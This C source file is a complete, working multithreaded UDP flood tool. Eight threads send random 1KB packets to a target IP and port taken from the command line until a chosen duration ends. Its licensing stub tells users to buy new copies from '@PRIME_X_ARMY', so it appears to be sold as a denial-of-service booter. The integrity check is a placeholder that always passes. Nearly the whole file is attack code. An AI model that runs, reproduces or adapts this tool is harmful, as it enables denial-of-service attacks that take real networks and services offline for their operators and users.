#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <time.h>
#include <pthread.h>

// कॉन्फ़िगरेशन
#define EXPIRY_DATE "2035-09-30" 
#define WARNING_MESSAGE "Program expired. Buy new from @PRIME_X_ARMY. Deleting you can't modify code by @PRIME_X_ARMY"
#define NUM_THREADS 8
#define PACKET_SIZE 1024 // 1KB Payload

// ग्लोबल वैरियेबल्स
time_t start_time;
int duration_seconds;

// --- सुरक्षा और लाइसेंसिंग फ़ंक्शन ---

int check_expiry() {
    struct tm current_tm;
    time_t current_time_t;
    int expiry_year, expiry_month, expiry_day;
    int current_year, current_month, current_day;

    current_time_t = time(NULL);
    localtime_r(&current_time_t, &current_tm);

    if (sscanf(EXPIRY_DATE, "%d-%d-%d", &expiry_year, &expiry_month, &expiry_day) != 3) {
        fprintf(stderr, "Invalid date format. Use YYYY-MM-DD.\n");
        return 0;
    }

    current_year = current_tm.tm_year + 1900;
    current_month = current_tm.tm_mon + 1;
    current_day = current_tm.tm_mday;
    
    long current_date_val = (long)current_year * 10000 + current_month * 100 + current_day;
    long expiry_date_val = (long)expiry_year * 10000 + expiry_month * 100 + expiry_day;

    if (current_date_val > expiry_date_val) {
        fprintf(stderr, "\nERROR: %s\n", WARNING_MESSAGE); 
        return 0;
    }
    
    return 1;
}

int check_sha256_integrity() {
    return 1; // इंटीग्रिटी चेक प्लेसहोल्डर
}

// --- UDP फ्लडिंग फ़ंक्शन ---

struct flood_data {
    const char *ip;
    int port;
    int thread_id;
};

void *flood_worker(void *arg) {
    struct flood_data *data = (struct flood_data *)arg;
    int sock;
    struct sockaddr_in target_addr;
    char buffer[PACKET_SIZE]; // 1KB Payload Buffer

    if ((sock = socket(AF_INET, SOCK_DGRAM, 0)) < 0) { // UDP Socket
        perror("Socket creation failed");
        return NULL;
    }

    memset(&target_addr, 0, sizeof(target_addr));
    target_addr.sin_family = AF_INET;
    target_addr.sin_port = htons(data->port);

    if (inet_pton(AF_INET, data->ip, &target_addr.sin_addr) <= 0) {
        perror("Invalid address");
        close(sock);
        return NULL;
    }

    // रैंडम 1KB पेलोड
    srand(time(NULL) ^ data->thread_id);
    for (size_t i = 0; i < PACKET_SIZE; i++) {
        buffer[i] = (char)rand();
    }

    while ((time(NULL) - start_time) < duration_seconds) {
        if (sendto(sock, buffer, PACKET_SIZE, 0, (struct sockaddr *)&target_addr, sizeof(target_addr)) < 0) {
            // Sendto failed (continuing)
        }
    }

    close(sock);
    return NULL;
}


int main(int argc, char *argv[]) {
    
    if (!check_sha256_integrity()) return 1;
    if (!check_expiry()) return 1;

    if (argc != 4) {
        fprintf(stderr, "Usage: %s <IP> <port> <duration>\n", argv[0]);
        return 1;
    }

    const char *target_ip = argv[1];
    int target_port = atoi(argv[2]);
    duration_seconds = atoi(argv[3]);

    if (target_port <= 0 || duration_seconds <= 0) {
        fprintf(stderr, "Invalid port or duration.\n");
        return 1;
    }

    printf("Starting UDP Flood on %s:%d for %d seconds with %d threads...\n", 
           target_ip, target_port, duration_seconds, NUM_THREADS);

    pthread_t threads[NUM_THREADS];
    struct flood_data thread_data[NUM_THREADS];
    start_time = time(NULL);

    for (int i = 0; i < NUM_THREADS; i++) {
        thread_data[i].ip = target_ip;
        thread_data[i].port = target_port;
        thread_data[i].thread_id = i + 1;

        if (pthread_create(&threads[i], NULL, flood_worker, &thread_data[i]) != 0) {
            perror("Thread creation failed");
            break; 
        }
    }

    for (int i = 0; i < NUM_THREADS; i++) {
        pthread_join(threads[i], NULL);
    }

    printf("Flood finished. Program exiting.\n");

    return 0;
}